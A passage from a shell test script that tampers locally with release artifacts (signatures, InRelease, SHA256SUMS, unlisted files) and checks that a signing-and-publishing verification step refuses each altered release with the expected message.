		tail -n 20 "$log" >&2
		fail "$name: P3 accepted it"
	fi
	grep -q -- "$pattern" "$log" || { tail -n 20 "$log" >&2; fail "$name: refused, but not for '$pattern'"; }
	grep -m 2 -- "$pattern" "$log" | sed 's/^/  refused: /' >&2
	PASSED=$((PASSED + 1))
}
p3copy() { rm -rf "$W/p-$1"; cp -R "$PUB_DIR" "$W/p-$1"; echo "$W/p-$1"; }

d=$(p3copy sig)
python3 -I - "$d/uptight-agent-$V-linux-arm64.sig" <<'PY'
import sys
p = sys.argv[1]
lines = open(p).read().split("\n")
sig = lines[5]
lines[5] = ("A" if sig[0] != "A" else "B") + sig[1:]
open(p, "w").write("\n".join(lines))
PY
p3_refused sig "an agent signature does not verify" "$d"

d=$(p3copy sig-other-binary)
cp "$d/uptight-agent-$V-linux-amd64.sig" "$d/uptight-agent-$V-linux-arm64.sig"
p3_refused sig-other-binary "an agent signature does not verify" "$d"

d=$(p3copy inrelease)
t=$W/tmp/sigs
rm -rf "$t"
mkdir -p "$t"
"$here/verify-release.sh" untar "$d/apt-signatures-$V.tar" "$t"
sed -i 's/^Suite: stable$/Suite: unstable/' "$t/dists/stable/InRelease"
(cd "$t" && tar --owner=0 --group=0 -cf "$d/apt-signatures-$V.tar" dists)
p3_refused inrelease "InRelease does not verify" "$d"

d=$(p3copy inrelease-other)
t=$W/tmp/sigs2
rm -rf "$t"
mkdir -p "$t/dists/stable"
"$here/verify-release.sh" untar "$d/apt-signatures-$V.tar" "$t"
# A valid signature, but over another Release (the previous one).
cp "$PREV/dists/stable/InRelease" "$t/dists/stable/InRelease"
(cd "$t" && tar --owner=0 --group=0 -cf "$d/apt-signatures-$V.tar" dists)
p3_refused inrelease-other "InRelease does not sign this Release" "$d"

d=$(p3copy sums)
printf 'x' >>"$d/uptight-agent.service"
p3_refused sums "uptight-agent.service does not match SHA256SUMS" "$d"

d=$(p3copy unlisted)
echo "extra" >"$d/extra-tool.sh"
p3_refused unlisted "extra-tool.sh is not in SHA256SUMS" "$d"

d=$(p3copy unlisted-sig)
echo "-----BEGIN PGP SIGNATURE-----" >"$d/uptight.asc"
p3_refused unlisted-sig "uptight.asc is not a file of this release" "$d"

d=$(p3copy other-index)
cp "$d/apt-index-$V.tar" "$d/apt-index-x.tar"
p3_refused other-index "apt-index-x.tar is not a file of this release" "$d"

d=$(p3copy pro-unsigned)
rm -rf "$W/pp-pro-unsigned"
cp -R "$W/published-pro" "$W/pp-pro-unsigned"
echo "evil" >"$W/pp-pro-unsigned/SHA256SUMS"
PRO_DIR_P3=$W/pp-pro-unsigned p3_refused pro-unsigned "pro/SHA256SUMS is not in SHA256SUMS" "$d"

d=$(p3copy sums-asc)
sed -i '1s/^/0000000000000000000000000000000000000000000000000000000000000000  forged\n/' "$d/SHA256SUMS"
p3_refused sums-asc "SHA256SUMS.asc does not verify" "$d"

echo "" >&2
echo "test-signing: OK: the untampered release signs and publishes; $PASSED checks passed, every tampering refused" >&2
